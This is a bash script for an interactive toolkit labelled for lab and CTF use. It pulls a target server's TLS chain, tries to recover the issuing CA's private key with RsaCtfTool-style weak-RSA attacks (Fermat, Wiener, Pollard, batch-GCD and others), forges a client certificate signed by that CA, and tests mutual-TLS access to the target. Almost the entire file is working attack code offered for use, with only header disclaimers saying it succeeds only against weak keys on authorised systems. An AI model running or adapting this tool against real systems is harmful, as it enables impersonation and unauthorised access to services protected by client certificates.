#!/usr/bin/env bash
# =============================================================================
#  ███╗   ███╗████████╗██╗     ███████╗     ██████╗ █████╗
#  ████╗ ████║╚══██╔══╝██║     ██╔════╝    ██╔════╝██╔══██╗
#  ██╔████╔██║   ██║   ██║     ███████╗    ██║     ███████║
#  ██║╚██╔╝██║   ██║   ██║     ╚════██║    ██║     ██╔══██║
#  ██║ ╚═╝ ██║   ██║   ███████╗███████║    ╚██████╗██║  ██║
#  ╚═╝     ╚═╝   ╚═╝   ╚══════╝╚══════╝     ╚═════╝╚═╝  ╚═╝
#         TLS / CA toolkit  --  LAB & CTF USE ONLY
# -----------------------------------------------------------------------------
#  What it does:
#    [b] fetch a target's TLS chain -> identify the CA -> attempt to recover the
#        CA private key with RsaCtfTool (you pick which attack(s)) -> forge a
#        client cert signed by that CA -> test mTLS access.
#    [c] same, but using CA certs already sitting in the current directory.
#    [s] choose which RsaCtfTool attack(s) to run (dropdown).
#    [l] list the full attack catalogue.
#    [a] scan & optionally delete the local artifacts this tool creates.
#
#  IMPORTANT: every recovery attack only succeeds against a *deliberately weak*
#  key (close primes, ROCA, reused primes, tiny d, ...). It cannot factor a
#  properly generated CA key. Use only on systems you own or are authorised to
#  test (CTF boxes, your own lab). See README.md.
# =============================================================================

set -euo pipefail
umask 077                 # new files default to rw------- (private)
shopt -s nullglob         # empty globs expand to nothing, not the literal pattern

# Require bash >= 4 (mapfile, associative arrays in lib/attacks.sh).
if (( BASH_VERSINFO[0] < 4 )); then
  echo "[-] This script needs bash >= 4.0 (found ${BASH_VERSION})." >&2
  exit 1
fi

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"

# Pull in the attack catalogue + picker, and the startup banner.
# shellcheck source=lib/attacks.sh
source "${SCRIPT_DIR}/lib/attacks.sh"
# shellcheck source=lib/banner.sh
source "${SCRIPT_DIR}/lib/banner.sh"

# Which attack(s) RsaCtfTool will run. "all" tries everything in turn.
# Can be pre-pinned non-interactively:  ATTACKS=fermat ./toolkit.sh
if [ -n "${ATTACKS:-}" ]; then
  SELECTED_ATTACKS="${ATTACKS}"; ATTACKS_PRESET=1
else
  SELECTED_ATTACKS="all"; ATTACKS_PRESET=0
fi

# Optional: DEBUG=1 ./toolkit.sh -> show RsaCtfTool stderr live instead of logging it.
DEBUG="${DEBUG:-0}"

###############################################################################
#  Dependency / tool resolution
###############################################################################

# Resolve the RsaCtfTool entry point. Order of preference:
#   1) $RSACTFTOOL if exported by the user
#   2) RsaCtfTool.py sitting next to this script (or a symlink to it)
#   3) RsaCtfTool.py on PATH
# If none is found we fall back to the bundled tools/fermat_attack.py, but ONLY
# the 'fermat' attack is then available.
RSACTFTOOL=""
# Transparent offline engine used when RsaCtfTool isn't present. Implements the
# classic key-recovery attacks from scratch (fermat / smallq / pollard_rho /
# pollard_p_1 / wiener / batch-GCD). See tools/rsa_recover.py.
OFFLINE_ENGINE="${SCRIPT_DIR}/tools/rsa_recover.py"

resolve_rsactftool() {
  if [ -n "${RSACTFTOOL:-}" ] && [ -f "$RSACTFTOOL" ]; then return 0; fi
  if [ -f "${SCRIPT_DIR}/RsaCtfTool.py" ]; then RSACTFTOOL="${SCRIPT_DIR}/RsaCtfTool.py"; return 0; fi
  if command -v RsaCtfTool.py >/dev/null 2>&1; then RSACTFTOOL="$(command -v RsaCtfTool.py)"; return 0; fi
  RSACTFTOOL=""   # not found
  return 1
}

check_deps() {
  local missing=0
  for bin in openssl python3; do
    command -v "$bin" >/dev/null 2>&1 || { echo "[-] missing required tool: $bin" >&2; missing=1; }
  done
  if ! resolve_rsactftool; then
    echo "[!] RsaCtfTool.py not found next to the script or on PATH."
    echo "    Symlink it in, e.g.:  ln -s /root/RsaCtfTool/RsaCtfTool.py \"${SCRIPT_DIR}/RsaCtfTool.py\""
    echo "    Until then, the bundled offline engine (tools/rsa_recover.py) is used."
    [ -f "$OFFLINE_ENGINE" ] || { echo "[-] and tools/rsa_recover.py is also missing." >&2; missing=1; }
  else
    echo "[+] RsaCtfTool: ${RSACTFTOOL}"
  fi
  [ "$missing" -eq 0 ] || exit 1
}

###############################################################################
#  Small helpers
###############################################################################

# EOF-safe prompt: never aborts the script; leaves the answer in REPLY.
prompt() { local m="$1"; if ! IFS= read -r -p "$m" REPLY; then REPLY=""; echo; fi; }
press_enter() { IFS= read -r -p "Press Enter to continue..." _ || true; }

# Validate a hostname or IPv4 literal. Rejects shell/DN/config metacharacters so
# it is safe to interpolate into -subj and the OpenSSL ext file. (No IPv6.)
valid_host() {
  local h="$1"
  [ -n "$h" ] && [ "${#h}" -le 253 ] && [[ "$h" != *".."* ]] \
    && [[ "$h" =~ ^[A-Za-z0-9]([A-Za-z0-9.-]*[A-Za-z0-9])?$ ]]
}
valid_port() { local p="$1"; [[ "$p" =~ ^[0-9]+$ ]] && (( p >= 1 && p <= 65535 )); }

# Run a network command under a timeout if `timeout` exists.
net() { if command -v timeout >/dev/null 2>&1; then timeout 20 "$@"; else "$@"; fi; }

# Does a recovered private key match a certificate's public key?
key_matches_cert() {
  local key="$1" cert="$2" kf cf
  kf="$(openssl pkey -in "$key" -pubout 2>/dev/null | openssl sha256 2>/dev/null)" || return 1
  cf="$(openssl x509 -in "$cert" -noout -pubkey 2>/dev/null | openssl sha256 2>/dev/null)" || return 1
  [ -n "$kf" ] && [ "$kf" = "$cf" ]
}

# Recover a private key for $pub using the SELECTED_ATTACKS. On success leaves
# the key (mode 600) in $out and returns 0.
recover_key() {
  local pub="$1" out="$2" label="$3"
  local raw="${out%.pem}.rsactftool.out" err="${out%.pem}.rsactftool.err"
  echo "[+] Recovering ${label} key  (attacks: ${SELECTED_ATTACKS}) ..."

  if [ -n "${RSACTFTOOL:-}" ]; then
    if [ "$DEBUG" = "1" ]; then
      python3 "$RSACTFTOOL" --publickey "$pub" --attack "$SELECTED_ATTACKS" --private > "$raw" || true
    else
      python3 "$RSACTFTOOL" --publickey "$pub" --attack "$SELECTED_ATTACKS" --private > "$raw" 2>"$err" || true
    fi
  else
    # No RsaCtfTool: use the transparent offline engine. It runs whichever of
    # the selected attacks it supports; specialised ones (roca, ecm, qs, the
    # lattice attacks) print a note and are skipped -- those need real RsaCtfTool.
    echo "    [i] RsaCtfTool absent -> using offline engine (tools/rsa_recover.py)."
    python3 "$OFFLINE_ENGINE" --publickey "$pub" --attack "$SELECTED_ATTACKS" > "$raw" 2>"$err" || true
  fi

  awk '/BEGIN (RSA )?PRIVATE KEY/,/END (RSA )?PRIVATE KEY/ {print}' "$raw" > "$out" || true
  if [ -s "$out" ]; then
    chmod 600 "$out"; echo "[+] Recovered ${label} key -> ${out}"; return 0
  fi
  rm -f "$out"; echo "[-] Could not recover ${label} key with the selected attack(s)."; return 1
}

# Generate client key+CSR+ext, sign with the CA, verify, and test mTLS.
# Args: HOST PORT CA_CERT CA_KEY VERIFY_CA [UNTRUSTED]
forge_and_test() {
  local HOST="$1" PORT="$2" CA_CERT="$3" CA_KEY="$4" VERIFY_CA="${5:-$3}" UNTRUSTED="${6:-}"

  if ! key_matches_cert "$CA_KEY" "$CA_CERT"; then
    echo "[-] Recovered key doesn't match ${CA_CERT}; aborting (signing would fail)." >&2; return 1
  fi

  echo "[+] Generating client key + CSR ..."
  openssl genrsa -out myclient.key 2048
  chmod 600 myclient.key
  openssl req -new -key myclient.key -out myclient.csr \
    -subj "/C=XX/ST=CTF/L=Lab/O=CTF Client/OU=RedTeam/CN=${HOST}"

  # HOST is validated before we reach here, so this heredoc can't be used to
  # smuggle extra extension lines.
  cat > myclient.ext <<EOF
basicConstraints = CA:FALSE
keyUsage = digitalSignature, keyEncipherment
extendedKeyUsage = clientAuth
subjectAltName = DNS:${HOST}
EOF
  chmod 600 myclient.ext

  echo "[+] Signing client CSR with ${CA_CERT} ..."
  openssl x509 -req -in myclient.csr -CA "$CA_CERT" -CAkey "$CA_KEY" -CAcreateserial \
    -out myclient.crt -days 365 -sha256 -extfile myclient.ext
  chmod 644 myclient.crt

  echo "[+] Verifying forged client cert ..."
  local vcmd=(openssl verify -CAfile "$VERIFY_CA")
  [ -n "$UNTRUSTED" ] && [ -f "$UNTRUSTED" ] && vcmd+=(-untrusted "$UNTRUSTED")
  "${vcmd[@]}" myclient.crt || { echo "[-] Verification failed." >&2; return 1; }
  echo "[+] myclient.crt: OK"

  local URL="https://${HOST}:${PORT}/"
  echo "[+] Testing mTLS access to ${URL} ..."
  if command -v curl >/dev/null 2>&1; then
    net curl -v --cert myclient.crt --key myclient.key --cacert "$VERIFY_CA" "$URL" || true
  else
    echo "[-] curl not found; test manually:"
    echo "    openssl s_client -connect ${HOST}:${PORT} -cert myclient.crt -key myclient.key -CAfile ${VERIFY_CA}"
  fi
}

###############################################################################
#  [a] artifact scan / delete
###############################################################################
scan_artifacts() {
  echo "[+] Scanning for artifacts (maxdepth 3) ..."
  local A=()
  while IFS= read -r -d '' f; do A+=("$f"); done < <(find . -maxdepth 3 \( \
      -name 'chain.pem' -o -name 'cert*.pem' -o -name '*root_ca*.pem' -o -name '*web_ca*.pem' \
      -o -name 'myclient.*' -o -name '*.srl' -o -name '*rsactftool.out' -o -name '*rsactftool.err' \
      -o -name 'ca_attack_*' \) -print0 | sort -z)
  if [ "${#A[@]}" -eq 0 ]; then echo "[*] No artifacts found."; return 0; fi
  local i=1; for f in "${A[@]}"; do printf "  %2d) %s\n" "$i" "$f"; i=$((i+1)); done
  echo; echo "Delete: numbers (e.g. 1 3) | 'all' | 'none'/Enter to keep"
  prompt "Your choice: "; local c="$REPLY"
  if [[ -z "$c" || "$c" =~ ^[Nn][Oo][Nn][Ee]$ ]]; then echo "[*] Keeping all."; return 0; fi
  if [[ "$c" =~ ^[Aa][Ll][Ll]$ ]]; then
    prompt "Really delete ALL ${#A[@]}? [y/N]: "; [[ "$REPLY" =~ ^[Yy]$ ]] || { echo "[*] Aborted."; return 0; }
    for f in "${A[@]}"; do [ -e "$f" ] && { echo "  rm -rf $f"; rm -rf -- "$f"; }; done
    echo "[+] Done."; return 0
  fi
  for t in $c; do
    [[ "$t" =~ ^[0-9]+$ ]] || { echo "[-] skip '$t'"; continue; }
    (( t>=1 && t<=${#A[@]} )) || { echo "[-] $t out of range"; continue; }
    local p="${A[$((t-1))]}"; [ -e "$p" ] && { echo "[!] deleting $p"; rm -rf -- "$p"; } || echo "[-] gone: $p"
  done
  echo "[+] Deletion pass complete."
}

###############################################################################
#  [b] full flow from a live target
###############################################################################
full_flow_from_website() {
  prompt "Target host (hostname or IPv4): "; local HOST="$REPLY"
  valid_host "$HOST" || { echo "[-] invalid host" >&2; return; }
  prompt "Port [443]: "; local PORT="${REPLY:-443}"
  valid_port "$PORT" || { echo "[-] invalid port" >&2; return; }

  local WORKDIR="${PWD}/ca_attack_${HOST}_$(date +%s)"
  mkdir -p "$WORKDIR"; echo "[+] Working dir: $WORKDIR"

  ( cd "$WORKDIR"          # subshell: original CWD always restored
    echo "[+] Fetching chain from ${HOST}:${PORT} ..."
    echo | net openssl s_client -servername "$HOST" -connect "${HOST}:${PORT}" -showcerts 2>/dev/null \
      | sed -n '/BEGIN CERTIFICATE/,/END CERTIFICATE/p' > chain.pem || true
    [ -s chain.pem ] || { echo "[-] no certs fetched" >&2; exit 1; }

    echo "[+] Splitting chain ..."
    awk '/BEGIN CERTIFICATE/{c++;f=sprintf("cert%d.pem",c)} f{print>f} /END CERTIFICATE/{if(f)close(f)}' chain.pem
    local CERTS=(cert*.pem); [ "${#CERTS[@]}" -gt 0 ] || { echo "[-] split produced nothing" >&2; exit 1; }
    echo "[+] ${#CERTS[@]} cert(s): ${CERTS[*]}"

    local ROOT="" WEB=""
    echo "[+] Identifying CA certs ..."
    for f in "${CERTS[@]}"; do
      local info s i; info="$(openssl x509 -in "$f" -noout -subject -issuer -text)"
      grep -q 'CA:TRUE' <<<"$info" || continue
      s="$(grep '^subject=' <<<"$info" | head -1)"; s="${s#subject=}"
      i="$(grep '^issuer='  <<<"$info" | head -1)"; i="${i#issuer=}"
      if [ "$s" = "$i" ]; then echo "    $f -> ROOT"; ROOT="$f"; else echo "    $f -> intermediate"; WEB="$f"; fi
    done
    [ -n "$ROOT" ] || { echo "[-] no self-signed root in chain (servers often omit it)" >&2; exit 1; }
    cp "$ROOT" root_ca.pem; chmod 644 root_ca.pem
    [ -n "$WEB" ] && { cp "$WEB" web_ca.pem; chmod 644 web_ca.pem; }

    openssl x509 -in root_ca.pem -pubkey -noout > root_ca_pub.pem; chmod 644 root_ca_pub.pem
    [ -f web_ca.pem ] && { openssl x509 -in web_ca.pem -pubkey -noout > web_ca_pub.pem; chmod 644 web_ca_pub.pem; }

    local CA_CERT="" CA_KEY="" UNTRUSTED=""
    if recover_key root_ca_pub.pem root_ca_priv.pem "ROOT CA"; then
      CA_CERT=root_ca.pem; CA_KEY=root_ca_priv.pem
    elif [ -f web_ca_pub.pem ] && recover_key web_ca_pub.pem web_ca_priv.pem "INTERMEDIATE CA"; then
      CA_CERT=web_ca.pem; CA_KEY=web_ca_priv.pem; UNTRUSTED=web_ca.pem
    else
      echo "[-] No CA key recovered; cannot forge." >&2; exit 1
    fi
    forge_and_test "$HOST" "$PORT" "$CA_CERT" "$CA_KEY" root_ca.pem "$UNTRUSTED" || exit 1
  ) || { echo "[-] Full flow did not complete."; return; }
  echo; echo "[+] Full flow complete. Artifacts in: $WORKDIR"
}

###############################################################################
#  [c] forge using CA certs already in the current dir
###############################################################################
forge_from_existing_certs() {
  echo "[+] Using CA certs in the current directory."
  prompt "Host for CN/SAN (hostname or IPv4): "; local HOST="$REPLY"
  valid_host "$HOST" || { echo "[-] invalid host" >&2; return; }
  prompt "Port [443] (test step): "; local PORT="${REPLY:-443}"
  valid_port "$PORT" || { echo "[-] invalid port" >&2; return; }

  local ROOT="" WEB=""
  [ -f root_ca.pem ] && { ROOT=root_ca.pem; echo "[+] found root_ca.pem"; }
  [ -f web_ca.pem ]  && { WEB=web_ca.pem;  echo "[+] found web_ca.pem"; }
  [ -n "$ROOT$WEB" ] || { echo "[-] no root_ca.pem / web_ca.pem here" >&2; return; }

  [ -n "$ROOT" ] && [ ! -f root_ca_pub.pem ] && openssl x509 -in root_ca.pem -pubkey -noout > root_ca_pub.pem
  [ -n "$WEB" ]  && [ ! -f web_ca_pub.pem ]  && openssl x509 -in web_ca.pem  -pubkey -noout > web_ca_pub.pem

  local CA_CERT="" CA_KEY="" VCA="" UNTRUSTED=""
  if [ -n "$ROOT" ] && recover_key root_ca_pub.pem root_ca_priv.pem "ROOT CA"; then
    CA_CERT=root_ca.pem; CA_KEY=root_ca_priv.pem; VCA=root_ca.pem
  elif [ -n "$WEB" ] && recover_key web_ca_pub.pem web_ca_priv.pem "INTERMEDIATE CA"; then
    CA_CERT=web_ca.pem; CA_KEY=web_ca_priv.pem
    if [ -n "$ROOT" ]; then VCA=root_ca.pem; UNTRUSTED=web_ca.pem; else VCA=web_ca.pem; fi
  else
    echo "[-] No CA key recovered from existing certs." >&2; return
  fi
  forge_and_test "$HOST" "$PORT" "$CA_CERT" "$CA_KEY" "$VCA" "$UNTRUSTED" \
    && echo "[+] Forge-from-existing complete."
}

###############################################################################
#  Main menu
###############################################################################
main_menu() {
  show_banner            # PsypherLabs banner, once at startup
  check_deps
  while true; do
    echo
    echo "============== CertForge · PsypherLabs · LAB/CTF ONLY =============="
    echo "Dir: ${PWD}"
    echo "Attacks selected: ${SELECTED_ATTACKS}"
    echo
    echo "  [s] Select attack(s) to use   (dropdown)"
    echo "  [l] List the attack catalogue"
    echo "  [b] Fetch website certs + forge client cert (full flow)"
    echo "  [c] Forge client cert from existing CA certs here"
    echo "  [a] Scan for artifacts (optionally delete)"
    echo "  [q] Quit"
    echo "==================================================================="
    echo
    local choice
    if ! IFS= read -r -p "Select [s/l/b/c/a/q]: " choice; then echo; echo "[*] EOF — exiting."; break; fi
    case "$choice" in
      s|S) choose_attacks ;;
      l|L) print_catalog; press_enter ;;
      b|B) full_flow_from_website; press_enter ;;
      c|C) forge_from_existing_certs; press_enter ;;
      a|A) scan_artifacts; press_enter ;;
      q|Q) echo "[*] Exiting."; break ;;
      "")  : ;;
      *)   echo "[-] Invalid choice." ;;
    esac
  done
}

main_menu
